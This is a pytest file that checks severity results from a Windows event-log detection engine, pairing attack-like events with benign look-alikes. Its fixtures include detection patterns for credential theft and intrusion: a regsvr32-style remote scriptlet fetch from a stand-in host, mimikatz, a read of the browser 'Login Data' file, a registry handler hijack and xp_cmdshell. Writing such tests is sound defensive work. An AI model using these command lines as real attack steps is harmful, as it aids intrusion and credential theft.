"""Rules on single events: the attack each one was written for, next to the
ordinary event that looks like it."""
import pytest

from app.detection.event_rules import detect_event_rules
from app.detection_engine import DetectionEngine

SYSMON, APPX = "Microsoft-Windows-Sysmon/Operational", "Microsoft-Windows-Application-Experience/Program-Telemetry"
SYS, PF, USER = "C:\\Windows\\System32\\", "C:\\Program Files\\", "C:\\Users\\u\\Downloads\\"
EDGE = "C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe"
CLASSES = r"HKU\S-1-5-21-1-1000_Classes\ms-settings\shell\open\command\(Default)"
PRINTER = r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Print\Printers\P\CopyFiles\Module"
SCHEDULER = r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\WindowsUpdate\Orchestrator\UScheduler\1\cmdLine"
SPLIT = "&(" + "+".join(["'ab'"] * 20) + ")"


def _severity(event_id, channel, rows=None, **fields):
    rows = rows or [fields]
    rows = [{"event_id": event_id, "EventID": str(event_id), "channel": channel,
             "timestamp": "2026-01-01 10:00:00", **r} for r in rows]
    engine = DetectionEngine()
    detect_event_rules(engine, "evtx_x", rows)
    order = ["info", "low", "medium", "high", "critical"]
    return max((f["severity"] for f in engine.findings), key=order.index, default=None)


@pytest.mark.parametrize("event_id,fields,severity", [
    (1, dict(Image=SYS + "cmd.exe", ParentImage=EDGE, CommandLine="cmd.exe"), "high"),
    (1, dict(Image=SYS + "cmd.exe", ParentImage=EDGE, CommandLine='cmd /d /c "h.bat" chrome-extension://a/'), None),
    (1, dict(Image="C:\\ProgramData\\j.exe", CommandLine="j.exe /u /s /i:http://a.b/c x.dll"), "high"),
    (1, dict(Image=SYS + "regsvr32.exe", CommandLine="regsvr32 /s /i:user x.dll"), None),
    (1, dict(Image=SYS + "cmd.exe", ParentImage=SYS + "svchost.exe", CommandLine=SYS + "cmd.exe",
             ParentCommandLine="svchost.exe -k DcomLaunch -p -s PlugPlay"), "high"),
    (1, dict(Image=SYS + "cmd.exe", ParentImage=SYS + "svchost.exe", CommandLine=SYS + "cmd.exe",
             ParentCommandLine="svchost.exe -k netsvcs -p -s Schedule"), None),
    (1, dict(Image=SYS + "WerFault.exe", ParentCommandLine="svchost.exe -k X -p -s EventLog"), "medium"),
    (1, dict(Image=SYS + "WerFault.exe", ParentCommandLine="svchost.exe -k X -p -s Audio"), None),
    (1, dict(Image=USER + "mimikatz.exe"), "high"), (1, dict(Image=USER + "notmimikatz.exe"), None),
    (3, dict(Image="C:\\Windows\\explorer.exe", Initiated="False", DestinationIp="10.0.0.5"), "medium"),
    (3, dict(Image="C:\\Windows\\explorer.exe", Initiated="True", DestinationIp="10.0.0.5"), None),
    (7, dict(Image=SYS + "lsass.exe", ImageLoaded="C:\\x.dll", Signed="false"), "high"),
    (7, dict(Image=SYS + "spoolsv.exe", ImageLoaded="C:\\x.dll", Signed="false"), "medium"),
    (7, dict(Image=SYS + "lsass.exe", ImageLoaded="C:\\x.dll", Signed="true"), None),
    (12, dict(TargetObject=r"HKLM\X\Environment\__PSLockdownPolicy", EventType="DeleteValue"), "medium"),
    (13, dict(TargetObject=r"HKLM\X\Environment\__PSLockdownPolicy", Details="4", EventType="SetValue"), None),
    (13, dict(TargetObject=r"HKLM\X\Microsoft.PowerShell\ExecutionPolicy", Details="Bypass"), "medium"),
    (13, dict(TargetObject=r"HKLM\X\Microsoft.PowerShell\ExecutionPolicy", Details="RemoteSigned"), None),
    (13, dict(TargetObject=CLASSES, Details=SYS + "cmd.exe /c x"), "high"),
    (13, dict(TargetObject=CLASSES, Details=f'"{PF}cmd tools\\a.exe" "%1"'), None),
    (13, dict(TargetObject=r"HKU\S\Software\Microsoft\IEAK\GroupPolicy\PendingGPOs\Path1", Details="c:\\a.inf"), "high"),
    (13, dict(TargetObject=SCHEDULER, Details=SYS + "cmd.exe"), "high"),
    (13, dict(TargetObject=SCHEDULER, Details=SYS + "usoclient.exe"), None),
    (13, dict(TargetObject=PRINTER, Details=SYS + "spool\\DRIVERS\\x64\\4\\t.dll"), "high"),
    (13, dict(TargetObject=PRINTER, Details="mscms.dll"), None),
    (13, dict(TargetObject=r"HKLM\X\SymbolicLinkValue", Details="y", Image=USER + "a.exe"), "medium"),
    (13, dict(TargetObject=r"HKLM\X\SymbolicLinkValue", Details="y", Image=SYS + "smss.exe"), None),
    (13, dict(TargetObject=r"HKLM\SAM\SAM\Domains\Account\Users\Names\bob\(Default)", Details="x"), "medium"),
    (13, dict(TargetObject=r"HKLM\SAM\SAM\Domains\Account\Users\Names\bob$\(Default)", Details="x"), "high"),
])
def test_sysmon(event_id, fields, severity):
    assert _severity(event_id, SYSMON, **fields) == severity


@pytest.mark.parametrize("event_id,fields,severity", [
    (4742, dict(SubjectUserSid="S-1-5-7", TargetUserName="DC$"), "high"),
    (4742, dict(SubjectUserSid="S-1-5-18", TargetUserName="DC$"), None),
    (4724, dict(TargetUserName="DC$"), "medium"), (4724, dict(TargetUserName="bob"), None),
    (4703, dict(EnabledPrivilegeList="SeDebugPrivilege", ProcessName=USER + "a.exe"), "low"),
    (4703, dict(EnabledPrivilegeList="SeDebugPrivilege", ProcessName=SYS + "a.exe"), None),
    (4985, dict(ProcessName="C:\\ProgramData\\a.exe"), "low"),
    (4648, dict(ProcessName=SYS + "inetsrv\\w3wp.exe", TargetUserName="bob"), "medium"),
    (4648, dict(ProcessName=SYS + "svchost.exe", TargetUserName="bob"), None),
    (4826, dict(TestSigning="%%1842"), "medium"), (4826, dict(TestSigning="%%1843"), None),
    (5142, dict(ShareLocalPath="c:\\windows\\system32"), "medium"), (5142, dict(ShareLocalPath="D:\\Data"), None),
    (4663, dict(ObjectName="C:\\x\\Login Data", ProcessName=USER + "a.exe"), "medium"),
    (4663, dict(ObjectName="C:\\x\\Login Data", ProcessName=EDGE), None),
    (4663, dict(ObjectName="C:\\x\\Login Data", ProcessName=PF + "AV\\scan.exe"), "low"),
    (5145, dict(ShareName="\\\\*\\C$", RelativeTargetName="a.exe", IpAddress="10.0.0.5"), "low"),
    (5145, dict(ShareName="\\\\*\\IPC$", RelativeTargetName="eventlog", IpAddress="10.0.0.5"), "medium"),
    (5145, dict(ShareName="\\\\*\\IPC$", RelativeTargetName="svcctl", IpAddress="10.0.0.5"), "low"),
    (5145, dict(ShareName="\\\\*\\IPC$", RelativeTargetName="svcctl", IpAddress="::1"), None),
    (5145, dict(ShareName="\\\\*\\IPC$", RelativeTargetName="samr", SubjectUserName="PC$"), None),
    (4799, dict(CallerProcessName=SYS + "net1.exe"), "low"), (4799, dict(CallerProcessName=SYS + "svchost.exe"), None),
])
def test_security(event_id, fields, severity):
    assert _severity(event_id, "Security", **fields) == severity


@pytest.mark.parametrize("event_id,channel,fields,severity", [
    (3001, "Application", dict(param1=SYS + "lsass.exe"), "medium"), (3001, "Application", dict(param1="a.exe"), None),
    (15281, "Application", dict(Data=["procedure", "sys.xp_cmdshell"]), "medium"),
    (15281, "System", dict(Data=["procedure", "sys.xp_cmdshell"]), None),
    (800, "Windows PowerShell", dict(Data=[SPLIT]), "high"),
    (800, "Windows PowerShell", dict(Data=["'a' + 'b' + 'c'"]), None),
    (800, "Windows PowerShell", dict(Data=[f"gc '{USER}x\\Chrome\\User Data\\Default\\Login Data'"]), "high"),
    (59, "Microsoft-Windows-Bits-Client/Operational", dict(url=SYS + "cmd.exe"), "high"),
    (59, "Microsoft-Windows-Bits-Client/Operational", dict(url="https://a.b/setup.exe"), None),
    (3, "Microsoft-Windows-Bits-Client/Operational", dict(processPath=SYS + "desktopimgdownldr.exe"), "medium"),
    (3, "Microsoft-Windows-Bits-Client/Operational", dict(processPath=SYS + "svchost.exe"), None),
    (17, APPX, dict(ResolverFiredEvent_ExePath=USER + "Invoice.cpl"), "medium"),
    (17, APPX, dict(ResolverFiredEvent_ExePath=USER + "setup.exe"), None),
    (500, APPX, dict(CompatibilityFixEvent_ExePath=SYS + "osk.exe"), "medium"),
    (500, APPX, dict(CompatibilityFixEvent_ExePath=PF + "a.exe"), None),
    (1149, "Microsoft-Windows-TerminalServices-RemoteConnectionManager/Operational", dict(EventXML_Param3="127.0.0.1"),
     "medium"),
    (1149, "Microsoft-Windows-TerminalServices-RemoteConnectionManager/Operational", dict(EventXML_Param3="10.0.0.5"),
     None),
    (148, "Microsoft-Windows-RemoteDesktopServices-RdpCoreTS/Operational", dict(ChannelName="MS_T120"), "medium"),
    (148, "Microsoft-Windows-RemoteDesktopServices-RdpCoreTS/Operational", dict(ChannelName="rdpdr"), None),
    (10016, "System", dict(param2="Remote", param9="10.0.0.5"), "medium"), (10016, "System", dict(param2="Local"), None),
])
def test_other_logs(event_id, channel, fields, severity):
    assert _severity(event_id, channel, **fields) == severity


def test_guessing_needs_many_accounts_in_a_short_time():
    fast = [dict(Status="0x18", IpAddress="1.1.1.1", TargetUserName=f"u{i}") for i in range(6)]
    assert _severity(4771, "Security", fast) == "medium"
    slow = [dict(r, timestamp=f"2026-01-01 {10 + i}:00:00") for i, r in enumerate(fast)]
    assert _severity(4771, "Security", slow) is None
    assert _severity(4771, "Security", [dict(r, TargetUserName="same") for r in fast]) is None
    sql = [dict(Data=["sa", " Reason: x", " [CLIENT: 1.1.1.1]"])] * 6
    assert _severity(18456, "Application", sql) == "medium"
    assert _severity(18456, "Application", sql[:3]) is None


def test_the_rules_run_in_a_normal_analysis():
    row = {"event_id": 800, "EventID": "800", "channel": "Windows PowerShell", "provider": "PowerShell",
           "timestamp": "2026-01-01 10:00:00", "Data": [SPLIT]}
    found = DetectionEngine().analyze({"evtx_Windows PowerShell": [row]})["findings"]
    assert any(f["mitre"] == "T1027" for f in found)
